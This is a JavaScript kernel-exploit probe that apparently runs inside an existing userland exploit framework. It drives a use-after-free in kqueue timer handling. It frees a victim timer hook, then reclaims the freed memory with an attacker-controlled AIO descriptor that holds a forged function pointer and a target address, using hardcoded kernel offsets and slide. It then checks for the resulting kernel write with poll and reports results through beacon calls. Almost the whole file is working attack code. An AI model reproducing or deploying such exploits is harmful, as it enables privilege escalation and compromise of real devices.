// probe413 — decoys, short sleep, then victim/close/aio — AIO persistent zone-128 reclaim, single-shot.
//
// aio_submit_cmd (669) is ungated in the accepting path and allocates a
// persistent, fully user-controlled count*0x28 array. count=3 -> 120 bytes ->
// zone 128. Batch mode (cmd=0x1001) uses a 0x108 reqhdr (zone 512), so the
// descriptor array is the FIRST zone-128 allocation in the handler.
//
// Sequence: arm 1024 past-deadline decoy timers (worker backlog) + one victim
// timer, close(kqVictim) frees the victim hook (LIFO head), then immediately
// aio_submit_cmd reclaims it. Descriptor offsets:
//   +0x48 = 0 (ta_link.next), +0x50 = 128 (ta_pending),
//   +0x58 = thunk (0x80472868), +0x60 = maxfilesperproc+slide (ta_context)
// If the victim task runs, write32(maxfilesperproc,128) -> poll(129) EINVAL.
const SYS = { kqueue: 362, kevent: 363, close: 6, aio_submit_cmd: 669, nanosleep: 240, poll: 209 };
const KD = 1024, BASE_NS = 100000;
const P413_THUNK0 = 0xffffffff80472868n, P413_MAXF0 = 0xffffffff83b60428n;
const P413_SLIDE = 0x5e220000n;
const P413_BIG = 129;
let decCh = 0, vicCh = 0, tsPast = 0, desc = 0, out = 0, pbig = 0, sleep50 = 0;
let kqDecoy = -1, kqVictim = -1;
let armDec = -2, armVic = -2, closeVic = -2, aio = -2, post129 = -2, post129e = -1, late129 = -2;
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillPast(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1); // filter -15, EV_ADD|EV_ONESHOT
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function buildDesc() {
  for (let i = 0; i < 0x78; i++) write8(desc + i, 0);
  const thunk = P413_THUNK0 + P413_SLIDE;
  const target = P413_MAXF0 + P413_SLIDE;
  write32(desc + 0x00, 0);            // desc0 token
  write32(desc + 0x20, 0xffffffff);   // desc0 fd = -1
  write32(desc + 0x28, 0);            // desc1 token
  write32(desc + 0x48, 0);            // desc1 fd == ta_link.next = 0
  write32(desc + 0x50, 128);          // desc2 token == ta_pending (u16)
  write64(desc + 0x58, thunk);        // ta_func
  write64(desc + 0x60, target);       // ta_context
  write32(desc + 0x68, 0);
  write32(desc + 0x70, 0xffffffff);   // desc2 fd = -1
}
function buildBig() {
  for (let i = 0; i < P413_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function poc_prepare() {
  decCh = malloc(KD * 0x20);
  vicCh = malloc(0x20);
  tsPast = malloc(16);
  desc = malloc(0x78);
  out = malloc(16);
  sleep50 = malloc(16);
  pbig = malloc(P413_BIG * 8);
  setTs(tsPast, -1, 0n);
  write64(sleep50, 0n); write64(sleep50 + 8, 50000n);
  fillPast(decCh, KD, 0x1000, tsPast);
  fillPast(vicCh, 1, 0x7000, tsPast);
  buildDesc();
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqDecoy' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqVictim' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    buildDesc();
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqDecoy, decCh, KD, 0, 0, 0], tag: 'armDec' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep50, 0], tag: 'sleep' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqVictim, vicCh, 1, 0, 0, 0], tag: 'armVic' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqVictim], tag: 'closeVic' },
      { rax: SYS.aio_submit_cmd, address: t.syscall_wrapper, args: [0x1001, desc, 3, 1, out], tag: 'aio' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    buildBig();
    return [{ rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P413_BIG, 0], tag: 'post129' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  buildBig();
  return [{ rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P413_BIG, 0], tag: 'late129' },
          { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) { kqDecoy = num(v[1]); kqVictim = num(v[2]); return false; }
  if (R === 1) {
    armDec = num(v[1]); armVic = num(v[3]); closeVic = num(v[4]); aio = num(v[5]);
    beacon('P413B', `armDec=${armDec}|armVic=${armVic}|close=${closeVic}|aio=${aio}|kq=${kqDecoy},${kqVictim}`);
    return false;
  }
  if (R === 2) {
    post129 = num(v[1]);
    const ep = v[2]; if (ep !== null && ep !== undefined) post129e = errnoAt(ep);
    beacon('P413P', `post129=${post129}/${post129e}`);
    return false;
  }
  late129 = num(v[1]);
  beacon('P413LATE', `late129=${late129}`);
  return false;
}
function poc_finish() {
  beacon('P413', `armDec=${armDec}|armVic=${armVic}|close=${closeVic}|aio=${aio}|post129=${post129}/${post129e}|late=${late129}`);
}
